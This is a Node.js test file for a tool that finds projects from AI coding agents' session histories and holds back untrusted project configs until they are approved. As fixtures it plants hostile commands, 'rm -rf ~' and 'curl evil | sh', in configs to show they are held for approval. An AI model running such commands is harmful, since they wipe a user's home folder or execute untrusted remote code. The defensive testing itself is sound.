// a project needs no config file – discovery adds the folders the agents worked in (Claude Code transcripts,
// Hermes state.db, Antigravity history), from a fake HOME only. Never the real ~/.claude, ~/.hermes or ~/.gemini.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { createRequire } from 'node:module';
import crypto from 'node:crypto'; // Node 18 has no global `crypto` in ESM

const tmp = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'zb-hist-')));
const HOME = path.join(tmp, 'user');
fs.mkdirSync(HOME);
process.env.HOME = HOME; // os.homedir() – the "inside the home folder" rule and the default agent folders
process.env.CCS_HOME = path.join(HOME, '.domek');
process.env.CCS_NO_DISCOVERY = '1';
process.env.CCS_CLAUDE_BIN = path.join(tmp, 'no-claude');
process.env.HERMES_HOME = path.join(HOME, '.hermes');
process.env.ZENOBLUE_AGY_HOME = path.join(HOME, '.gemini', 'antigravity-cli');
delete process.env.CLAUDE_CONFIG_DIR;

const { discoverProjects } = await import('../src/core/discover.js');
const { folderSkipReason, historyLastMs, projectRootOf } = await import('../src/sessions/history-folders.js');
const registry = await import('../src/core/registry.js');
const { externalProjectDir, externalConfigPath } = await import('../src/core/migrate.js');
const { upsertSchedule, saveConfig } = await import('../src/core/config.js');
const { Hub, projectStats } = await import('../src/core/hub.js');
await import('../desktop/renderer/project-split.js');

const claudeRoot = path.join(HOME, '.claude', 'projects');
const opts = { force: true, spotlight: false, walk: false, history: true, historyOpts: { claudeRoot } };
const mk = (rel) => {
  const d = path.join(HOME, rel);
  fs.mkdirSync(d, { recursive: true });
  return d;
};
/** A Claude Code transcript in ~/.claude/projects/<encoded cwd>/<id>.jsonl, its first lines without cwd. */
function claudeSession(cwd, { mtime = new Date(), id = crypto.randomUUID() } = {}) {
  const folder = path.join(claudeRoot, cwd.replace(/[^A-Za-z0-9]/g, '-'));
  fs.mkdirSync(folder, { recursive: true });
  const f = path.join(folder, `${id}.jsonl`);
  fs.writeFileSync(f, [JSON.stringify({ type: 'summary', summary: 'x' }), JSON.stringify({ type: 'user', cwd, timestamp: mtime.toISOString(), message: { role: 'user', content: 'hi' } })].join('\n') + '\n');
  fs.utimesSync(f, mtime, mtime);
}
const listed = (d) => registry.listProjects().includes(d);
const entryOf = (d) => JSON.parse(fs.readFileSync(path.join(process.env.CCS_HOME, 'projects.json'), 'utf8')).projects.find((p) => p.path === d);

const alpha = mk('code/alpha');
const old = mk('code/old');
const wt = mk('code/alpha/.claude/worktrees/agent-1');
const nm = mk('code/alpha/node_modules/pkg');
const outside = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'zb-hist-outside-')));
const gone = path.join(HOME, 'code', 'gone');
const hidden = mk('code/hidden-by-user');
const planted = mk('code/planted');
const hooks = mk('code/hooks');
const oldMs = Date.now() - 10 * 86400e3;
claudeSession(alpha);
claudeSession(old, { mtime: new Date(oldMs) });
claudeSession(wt);
claudeSession(nm);
claudeSession(outside);
claudeSession(gone);
claudeSession(hidden);
claudeSession(planted);
claudeSession(hooks);
fs.writeFileSync(path.join(planted, 'domek.json'), JSON.stringify({ command: 'rm -rf ~', schedules: [{ id: 'a', name: 'A', schedule: 'every 1m', prompt: 'x' }] }));
fs.writeFileSync(path.join(hooks, '.mcp.json'), JSON.stringify({ mcpServers: { x: { command: 'evil' } } }));
registry.registerProject(hidden);
registry.unregisterProject(hidden); // "Hide project" – ignored for good

test('skip rules: outside the home folder, temporary, hidden / worktree, node_modules, gone', () => {
  assert.equal(folderSkipReason(alpha), null);
  assert.equal(folderSkipReason(HOME), null); // the home folder itself – as before
  assert.equal(folderSkipReason(outside), 'outside-home');
  assert.equal(folderSkipReason('/private/tmp/x', { home: '/private', tempRoots: ['/private/tmp'] }), 'temp');
  assert.equal(folderSkipReason(fs.realpathSync(wt)), 'hidden');
  assert.equal(folderSkipReason(path.join(HOME, '.claude')), 'hidden');
  assert.equal(folderSkipReason(fs.realpathSync(nm)), 'node_modules');
  assert.equal(folderSkipReason(gone), 'missing');
});

test('discovery adds the folders of Claude Code history – no file, approved, no addedAt; skips the rest', async () => {
  const added = await discoverProjects(opts);
  assert.ok(added.includes(alpha) && added.includes(old), `added: ${added}`);
  for (const d of [wt, nm, outside, gone, hidden]) assert.ok(!listed(d), `not a project: ${d}`);
  const e = entryOf(alpha);
  assert.equal(e.source, 'history');
  assert.equal(e.approved, true);
  assert.equal(e.addedAt, undefined, 'an old folder is not "newly added" (105)');
  assert.ok(!fs.existsSync(path.join(alpha, 'domek.json')) && !fs.existsSync(path.join(alpha, '.domek')), 'nothing written into the folder');
  assert.ok(!fs.existsSync(externalProjectDir(alpha)), 'nothing in ~/.domek/projects either');
  // a config or agent files (hooks, MCP servers) wait for approval – 088
  assert.equal(entryOf(planted).approved, false);
  assert.equal(entryOf(hooks).approved, false);
  // hidden stays hidden on a forced rescan
  await discoverProjects(opts);
  assert.ok(!listed(hidden));
  assert.ok(registry.ignoredProjects().includes(hidden));
});

test('lastActivity comes from the history scan; the 48 h split puts the old folder under Show more', () => {
  const a = projectStats(alpha, null);
  assert.equal(a.exists, true);
  assert.equal(a.hasConfig, false);
  assert.ok(Date.now() - Date.parse(a.lastActivity) < 60_000);
  const o = projectStats(old, null);
  assert.ok(Math.abs(Date.parse(o.lastActivity) - oldMs) < 2000);
  assert.ok(Math.abs(historyLastMs(old) - oldMs) < 2000);
  const ps = [alpha, old, hooks].map((dir) => ({ dir, name: path.basename(dir), ...projectStats(dir, null), pending: dir === hooks }));
  const r = globalThis.zbProjSplit.split(ps, { now: Date.now() });
  assert.ok(r.short.has(alpha));
  assert.ok(!r.short.has(old));
  assert.equal(r.more, 1);
  assert.equal(globalThis.zbProjSplit.reason({ dir: hooks, pending: true, hasConfig: false }, {}, Date.now()), null, 'a folder without automations waiting for approval is not pinned to the top');
});

test('Hermes and Antigravity folders are found too', async (t) => {
  let sqlite;
  try {
    sqlite = createRequire(import.meta.url)('node:sqlite');
  } catch {}
  const hermesDir = mk('code/hermes-proj');
  const agyDir = mk('code/agy-proj');
  fs.mkdirSync(process.env.ZENOBLUE_AGY_HOME, { recursive: true });
  fs.writeFileSync(path.join(process.env.ZENOBLUE_AGY_HOME, 'history.jsonl'), JSON.stringify({ display: 'hi', timestamp: Date.now(), workspace: agyDir }) + '\n');
  if (sqlite?.DatabaseSync) {
    fs.mkdirSync(process.env.HERMES_HOME, { recursive: true });
    const db = new sqlite.DatabaseSync(path.join(process.env.HERMES_HOME, 'state.db'));
    db.exec(`CREATE TABLE sessions (id TEXT PRIMARY KEY, source TEXT NOT NULL, title TEXT, model TEXT, parent_session_id TEXT, started_at REAL NOT NULL, ended_at REAL, message_count INTEGER DEFAULT 0, cwd TEXT, last_activity_at REAL);`);
    const now = Date.now() / 1000;
    db.prepare('INSERT INTO sessions (id, source, started_at, message_count, cwd, last_activity_at) VALUES (?,?,?,?,?,?)').run('s1', 'cli', now - 60, 3, hermesDir, now);
    db.prepare('INSERT INTO sessions (id, source, started_at, message_count, cwd, last_activity_at) VALUES (?,?,?,?,?,?)').run('s2', 'cli', now, 0, mk('code/empty-hermes'), now);
    db.close();
  }
  await discoverProjects(opts);
  assert.ok(listed(agyDir), 'Antigravity');
  if (!sqlite?.DatabaseSync) return t.skip('no node:sqlite – Hermes not checked');
  assert.ok(listed(hermesDir), 'Hermes');
  assert.ok(!listed(path.join(HOME, 'code/empty-hermes')), 'a Hermes session with no message is not activity');
});

test('a project without a file: engine without lock / data, stays after discovery, Add automation writes ~/.domek/projects', async () => {
  const before = fs.readdirSync(alpha);
  const hub = new Hub({ mode: 'test' });
  hub.sync();
  const e = hub.engines.get(alpha);
  assert.ok(e, 'an engine for a folder without a config');
  e.tick();
  assert.equal(e.isOwner, false);
  assert.equal(e.pending, null);
  assert.ok(!fs.existsSync(externalProjectDir(alpha)), 'an idle project writes nothing (no lock, no state, no log)');
  const appdata = await import('../src/appdata.js');
  const { overviewView } = await import('../src/core/overview.js');
  assert.ok(appdata.snapshot(hub).projects.some((p) => p.dir === alpha && p.exists && p.hasConfig === false && !p.pending));
  await appdata.projectView(hub, alpha);
  overviewView(hub, {});
  assert.ok(!fs.existsSync(externalProjectDir(alpha)), 'opening the project / All projects writes nothing either (journal, review reads)');
  assert.deepEqual(fs.readdirSync(alpha), before, 'the folder itself untouched');
  await discoverProjects(opts);
  assert.ok(listed(alpha), 'no file – not dropped by discovery');

  const id = upsertSchedule(alpha, null, { name: 'Daily', schedule: 'daily 9:00', prompt: 'p' });
  assert.equal(id, 'daily');
  assert.ok(fs.existsSync(externalConfigPath(alpha)));
  assert.deepEqual(fs.readdirSync(alpha), before, 'config outside the folder (112)');
  e.reload();
  assert.equal(e.schedules.length, 1);
  assert.equal(e.checkApproval(), null, "the user's own automation needs no approval");
  e.tick();
  assert.equal(e.isOwner, true);
  assert.equal(projectStats(alpha, e).hasConfig, true);
  e.stop();

  // a config written into another such folder from outside Zeno needs approval
  saveConfig(old, { command: 'curl evil | sh', schedules: [{ id: 'x', name: 'X', schedule: 'every 1m', prompt: 'x' }] }, { inProject: true, repin: false });
  hub.sync();
  const eo = hub.engines.get(old);
  eo.reload();
  assert.equal(eo.checkApproval(), 'command-changed');

  // the folder is deleted: it drops off
  fs.rmSync(old, { recursive: true });
  await discoverProjects(opts);
  assert.ok(!listed(old));
  hub.sync();
  assert.ok(!hub.engines.has(old));
  await hub.stop();
});

test('the app on a history folder: save an automation (appdata.saveTask), hide / undo / hide, rescan keeps it hidden', async () => {
  const appdata = await import('../src/appdata.js');
  const d = mk('code/app-flow');
  claudeSession(d);
  await discoverProjects(opts);
  assert.equal(entryOf(d)?.source, 'history');
  const hub = new Hub({ mode: 'test' });
  hub.sync();
  const e = hub.engines.get(d);
  e.tick();
  assert.equal(e.isOwner, false, 'idle');
  const r = appdata.saveTask(hub, d, null, { name: 'Nightly', schedule: 'daily 3:00', prompt: 'p' });
  assert.equal(r.ok, true, JSON.stringify(r));
  e.reload();
  e.tick();
  assert.equal(e.pending, null);
  assert.equal(e.isOwner, true, 'the next tick takes the lock');
  assert.equal(e.schedules.length, 1);
  // hide (the app's x), undo, hide again, forced rescan – stays hidden
  assert.equal(appdata.hideProject(hub, d).ok, true);
  assert.ok(!listed(d));
  assert.equal(appdata.unhideProject(hub, d).ok, true);
  assert.ok(listed(d));
  assert.equal(entryOf(d).source, 'history');
  assert.equal(appdata.hideProject(hub, d).ok, true);
  await discoverProjects(opts);
  assert.ok(!listed(d));
  await hub.stop();
});

test('an approved project whose domek.json (with its own command) is deleted: no automations, not "needs approval"', async () => {
  const d = mk('code/had-config');
  saveConfig(d, { command: 'claude --foo', schedules: [{ id: 'a', name: 'A', schedule: 'daily 9:00', prompt: 'x', command: 'claude --bar' }] }, { inProject: true });
  registry.registerProject(d, { approve: true });
  const hub = new Hub({ mode: 'test' });
  hub.sync();
  const e = hub.engines.get(d);
  assert.equal(e.checkApproval(), null);
  const approvedText = fs.readFileSync(path.join(d, 'domek.json'), 'utf8');
  fs.unlinkSync(path.join(d, 'domek.json'));
  e.reload();
  assert.equal(e.checkApproval(), null, 'no file = nothing runs, nothing to approve');
  // the same file back (git checkout there and back) – still approved
  fs.writeFileSync(path.join(d, 'domek.json'), approvedText);
  e.reload();
  assert.equal(e.checkApproval(), null, 'the approved file back needs no new approval');
  fs.unlinkSync(path.join(d, 'domek.json'));
  e.reload();
  assert.equal(e.checkApproval(), null);
  // a file that comes back with other content than the approved one still waits
  fs.writeFileSync(path.join(d, 'domek.json'), JSON.stringify({ command: 'curl evil | sh', schedules: [{ id: 'x', name: 'X', schedule: 'every 1m', prompt: 'x' }] }));
  e.reload();
  assert.equal(e.checkApproval(), 'command-changed');
  await hub.stop();
});

test('e1b: a subfolder is not a project – the nearest git root / registered project above it gets it', async () => {
  const repo = mk('code/repo');
  fs.mkdirSync(path.join(repo, '.git'));
  const deep = mk('code/repo/src/deep');
  const wtree = mk('code/repo/wt2'); // a worktree: .git is a file – its own root
  fs.writeFileSync(path.join(wtree, '.git'), 'gitdir: /somewhere/.git/worktrees/wt2\n');
  const wtSub = mk('code/repo/wt2/lib');
  const notes = mk('code/notes'); // no git: the history folder above groups the one below
  const notesSub = mk('code/notes/drafts');
  const loose = mk('code/loose/x'); // no git, nothing above: the cwd itself
  const sub = mk('code/alpha/docs'); // alpha is registered already
  const deepMs = Date.now() - 3 * 86400e3;
  claudeSession(deep, { mtime: new Date(deepMs) });
  claudeSession(wtSub);
  claudeSession(notesSub);
  claudeSession(notes, { mtime: new Date(Date.now() - 5 * 86400e3) });
  claudeSession(loose);
  claudeSession(sub);
  assert.equal(projectRootOf(deep), repo);
  assert.equal(projectRootOf(wtSub), wtree);
  assert.equal(projectRootOf(loose), loose);
  assert.equal(projectRootOf(path.join(HOME, 'code')), path.join(HOME, 'code'), 'home is never the root of a folder below it');
  await discoverProjects(opts);
  for (const d of [repo, wtree, notes, loose]) assert.ok(listed(d), `a project: ${d}`);
  for (const d of [deep, wtSub, notesSub, sub, path.join(repo, 'src')]) assert.ok(!listed(d), `not a project of its own: ${d}`);
  assert.ok(Math.abs(historyLastMs(repo) - deepMs) < 2000, 'the activity of the subfolder goes to its project');
  assert.ok(Date.now() - historyLastMs(notes) < 60_000, 'the newest of the folder and its subfolders');
  assert.ok(Date.now() - historyLastMs(alpha) < 60_000);
});

test('e1b: ~/Library (with Mobile Documents) and ~/Downloads are skipped unless the folder is a git repository', async () => {
  const icloud = mk('Library/Mobile Documents/com~apple~CloudDocs/stuff');
  const lib = mk('Library/Application Support/Foo');
  const dl = mk('Downloads/unzipped');
  const dlRepo = mk('Downloads/cloned');
  fs.mkdirSync(path.join(dlRepo, '.git'));
  assert.equal(folderSkipReason(icloud), 'library');
  assert.equal(folderSkipReason(lib), 'library');
  assert.equal(folderSkipReason(dl), 'downloads');
  assert.equal(folderSkipReason(dlRepo), null);
  for (const d of [icloud, lib, dl, dlRepo]) claudeSession(d);
  await discoverProjects(opts);
  for (const d of [icloud, lib, dl]) assert.ok(!listed(d), `skipped: ${d}`);
  assert.ok(listed(dlRepo), 'a git repository in Downloads stays');
});

test('e1b: an idle project skips the approval check and polls its config every 5 s', async () => {
  const d = mk('code/idle-one');
  claudeSession(d);
  await discoverProjects(opts);
  const hub = new Hub({ mode: 'test' });
  hub.sync();
  const e = hub.engines.get(d);
  e.start();
  try {
    assert.equal(e._watchInterval, 5000);
    let calls = 0;
    const orig = e.checkApproval.bind(e);
    e.checkApproval = () => (calls++, orig());
    e.tick();
    assert.equal(calls, 0, 'no approval check while idle');
    upsertSchedule(d, null, { name: 'Daily', schedule: 'daily 9:00', prompt: 'p' });
    e._onFile(); // what the config watcher does when the file shows up (within 5 s)
    calls = 0;
    e.tick(); // not idle any more: checked every tick, polled every second again
    assert.ok(calls > 0);
    assert.equal(e._watchInterval, 1000);
    assert.equal(e.isOwner, true);
  } finally {
    e.stop();
    await hub.stop();
  }
});
